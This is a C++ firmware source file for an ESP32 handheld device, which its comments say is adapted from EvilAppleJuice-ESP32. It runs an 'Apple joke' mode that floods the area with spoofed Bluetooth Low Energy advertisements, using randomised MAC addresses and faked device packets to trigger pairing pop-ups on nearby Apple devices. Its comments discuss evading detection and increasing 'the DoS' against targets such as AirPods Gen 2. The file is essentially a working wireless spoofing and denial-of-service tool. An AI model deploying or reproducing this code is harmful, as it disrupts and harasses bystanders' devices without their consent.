#include "defines.h"

#if APPLE_JOKE
#include "appleJoke.h"

#include "esp_gap_ble_api.h"
#include <BLEDevice.h>
#include <BLEUtils.h>
#include <BLEServer.h>

#include "devices.hpp"

BLEAdvertising *pAdvertising;
BLEServer *pServer;

bool appleJokeRunning = false;
int appleDelay;

// Here init and loop is mostly just coppied from the EvilAppleJuice-ESP32 main.cpp
void initAppleJoke()
{
    appleJokeRunning = true;
    debugLog("Executing initAppleJoke");
    // Show text
    dis->fillScreen(SCWhite);
    simpleCenterText("Eating apples");
    disUp(true);

    // Init EvilAppleJuice
    BLEDevice::init(APPLE_JOKE_DEVICE_NAME);

    // Create the BLE Server
    pServer = BLEDevice::createServer();
    pAdvertising = pServer->getAdvertising();

    // seems we need to init it with an address in setup() step.
    esp_bd_addr_t null_addr = {0xFE, 0xED, 0xC0, 0xFF, 0xEE, 0x69};
    pAdvertising->setDeviceAddress(null_addr, BLE_ADDR_TYPE_RANDOM);
    appleDelay = APPLE_JOKE_DELAY;
}

void loopAppleJoke()
{
    debugLog("Executing loopAppleJoke");
    resetSleepDelay();
    // First generate fake random MAC
    esp_bd_addr_t dummy_addr = {0x00, 0x00, 0x00, 0x00, 0x00, 0x00};
    for (int i = 0; i < 6; i++)
    {
        dummy_addr[i] = betterRandom(256);

        // It seems for some reason first 4 bits
        // Need to be high (aka 0b1111), so we
        // OR with 0xF0
        if (i == 0)
        {
            dummy_addr[i] |= 0xF0;
        }
    }

    BLEAdvertisementData oAdvertisementData = BLEAdvertisementData();

    // Randomly pick data from one of the devices
    uint8_t packet[31];
    size_t packetLength = 0;
    int index = betterRandom(NUM_DEVICES);
    generatePacket(ALL_DEVICES[index], packet, packetLength);
    oAdvertisementData.addData((char *)packet, packetLength);

    /*  Page 191 of Apple's "Accessory Design Guidelines for Apple Devices (Release R20)" recommends to use only one of
          the three advertising PDU types when you want to connect to Apple devices.
              // 0 = ADV_TYPE_IND,
              // 1 = ADV_TYPE_SCAN_IND
              // 2 = ADV_TYPE_NONCONN_IND

          Randomly using any of these PDU types may increase detectability of spoofed packets.

          What we know for sure:
          - AirPods Gen 2: this advertises ADV_TYPE_SCAN_IND packets when the lid is opened and ADV_TYPE_NONCONN_IND when in pairing mode (when the rear case btton is held).
                            Consider using only these PDU types if you want to target Airpods Gen 2 specifically.
      */

    int adv_type_choice = betterRandom(3);
    if (adv_type_choice == 0)
    {
        pAdvertising->setAdvertisementType(ADV_TYPE_IND);
    }
    else if (adv_type_choice == 1)
    {
        pAdvertising->setAdvertisementType(ADV_TYPE_SCAN_IND);
    }
    else
    {
        pAdvertising->setAdvertisementType(ADV_TYPE_NONCONN_IND);
    }

    // Set the device address, advertisement data
    pAdvertising->setDeviceAddress(dummy_addr, BLE_ADDR_TYPE_RANDOM);
    pAdvertising->setAdvertisementData(oAdvertisementData);

    // Set advertising interval
    /*  According to Apple' Technical Q&A QA1931 (https://developer.apple.com/library/archive/qa/qa1931/_index.html), Apple recommends
        an advertising interval of 20ms to developers who want to maximize the probability of their BLE accessories to be discovered by iOS.

        These lines of code fixes the interval to 20ms. Enabling these MIGHT increase the effectiveness of the DoS. Note this has not undergone thorough testing.
    */

    // pAdvertising->setMinInterval(0x20);
    // pAdvertising->setMaxInterval(0x20);
    // pAdvertising->setMinPreferred(0x20);
    // pAdvertising->setMaxPreferred(0x20);

    // Start advertising
    debugLog("Sending Advertisement...");
    pAdvertising->start();

    bool ignoreDelay = false;
    switch (useButton())
    {
    case Up:
    {   
        appleDelay = appleDelay + 100;
        checkMaxMin(&appleDelay, 15000, 1, false);
        ignoreDelay = true;
        break;
    }
    case Down:
    {
        appleDelay = appleDelay - 100;
        checkMaxMin(&appleDelay, 15000, 1, false);
        ignoreDelay = true;
        break;
    }
    case LongUp:
    {
        appleDelay = appleDelay + 300;
        checkMaxMin(&appleDelay, 15000, 1, false);
        ignoreDelay = true;
        break;
    }
    case LongDown:
    {
        appleDelay = appleDelay - 300;
        checkMaxMin(&appleDelay, 15000, 1, false);
        ignoreDelay = true;
        break;
    }
    }
    debugLog("appleDelay is: " + String(appleDelay));
    if(ignoreDelay == false) {
        delayTask(appleDelay);
    }
    pAdvertising->stop();
}

void exitAppleJoke()
{
    debugLog("Executing exitAppleJoke");
    BLEDevice::deinit(true);
    appleJokeRunning = false;
}

#endif
